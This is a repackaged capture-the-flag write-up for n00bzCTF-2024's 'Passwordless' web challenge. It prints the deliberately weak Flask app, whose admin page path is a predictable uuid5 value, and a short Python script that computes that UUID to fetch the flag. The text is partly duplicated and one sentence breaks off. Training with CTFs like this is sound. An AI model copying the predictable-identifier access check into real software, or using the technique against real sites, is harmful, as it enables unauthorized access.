# n00bzCTF-2024

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7408E089405EB1D7`
> Repository: V3innn/ctf-writeups
> Original path: n00bzCTF-2024/Web-Passwordless/README.md
> Source: https://github.com/V3innn/ctf-writeups/blob/2c58e3f6450274631e5d4b21e033d7d385a35f78/n00bzCTF-2024/Web-Passwordless/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** N 00 BzCTF 2024
**Difficulty:** 

## Description

Tired of storing passwords? No worries! This super secure website is passwordless! Author: NoobMaster

## Concept

Tired of storing passwords? No worries! This super secure website is passwordless! Author: NoobMaster

## Objective

Reproduce the documented solution for n00bzCTF-2024 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Solution
- Solution (command 2)

## Tools

burpsuite, python, file

## Phases

### exploitation: Solution

We are given an python file that the website runs. Not something difficult here, it tell us straight forward that to get the flag you need to be the user "admin123" and have the uuid equal to "13371337-1337-1337-1337-133713371337" app.py: If we try to do it without some tool or script to intercept the requests we will failed cause after we insert the username as "admin123" a random uuid get generated and of course isn't the one that we want to get the flag. So, in order to take the flag we must

```python
#!/usr/bin/env python3
from flask import Flask, request, redirect, render_template, render_template_string
import subprocess
import urllib
import uuid
global leet

app = Flask(__name__)
flag = open('/flag.txt').read()
leet=uuid.UUID('13371337-1337-1337-1337-133713371337')

@app.route('/',methods=['GET','POST'])
def main():
    global username
    if request.method == 'GET':
        return render_template('index.html')
    elif request.method == 'POST':
        username = request.values['username']
        if username == 'admin123':
            return 'Stop trying to act like you are the admin!'
        uid = uuid.uuid5(leet,username) # super secure!
        return redirect(f'/{uid}')

@app.route('/')
def user_page(uid):
    if uid != str(uuid.uuid5(leet,'admin123')):
        return f'Welcome! No flag for you :('
    else:
        return flag

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=1337)
```

**Expected:** ┌──(vein㉿vein)-[~]
└─$ ./exploit.py      
[+] admin uuid: 3c68e6cc-15a7-59d4-823c-e7563bbb326c
<REDACTED_FLAG>

**Fallback:** If we try to do it without some tool or script to intercept the requests we will failed cause after we insert the username as "admin123" a random uuid get generated and of course isn't the one that we want to get the flag.

### exploitation: Solution (command 2)

We are given an python file that the website runs. Not something difficult here, it tell us straight forward that to get the flag you need to be the user "admin123" and have the uuid equal to "13371337-1337-1337-1337-133713371337" app.py: If we try to do it without some tool or script to intercept the requests we will failed cause after we insert the username as "admin123" a random uuid get generated and of course isn't the one that we want to get the flag. So, in order to take the flag we must

```python
#!/usr/bin/env python3
import uuid
from requests import get

url = "http://{target_ip}:40150/"

leet = uuid.UUID('13371337-1337-1337-1337-133713371337')
admin_username = 'admin123'

admin_uid = uuid.uuid5(leet, admin_username)
print('[+] admin uuid: ' + str(admin_uid))

r = get(url=url+str(admin_uid))
print(r.text)
```

**Expected:** ┌──(vein㉿vein)-[~]
└─$ ./exploit.py      
[+] admin uuid: 3c68e6cc-15a7-59d4-823c-e7563bbb326c
<REDACTED_FLAG>

**Fallback:** If we try to do it without some tool or script to intercept the requests we will failed cause after we insert the username as "admin123" a random uuid get generated and of course isn't the one that we want to get the flag.

## Source

- Repository: `V3innn/ctf-writeups`
- Path: `n00bzCTF-2024/Web-Passwordless/README.md`
- Commit: `2c58e3f6450274631e5d4b21e033d7d385a35f78`
- URL: https://github.com/V3innn/ctf-writeups/blob/2c58e3f6450274631e5d4b21e033d7d385a35f78/n00bzCTF-2024/Web-Passwordless/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
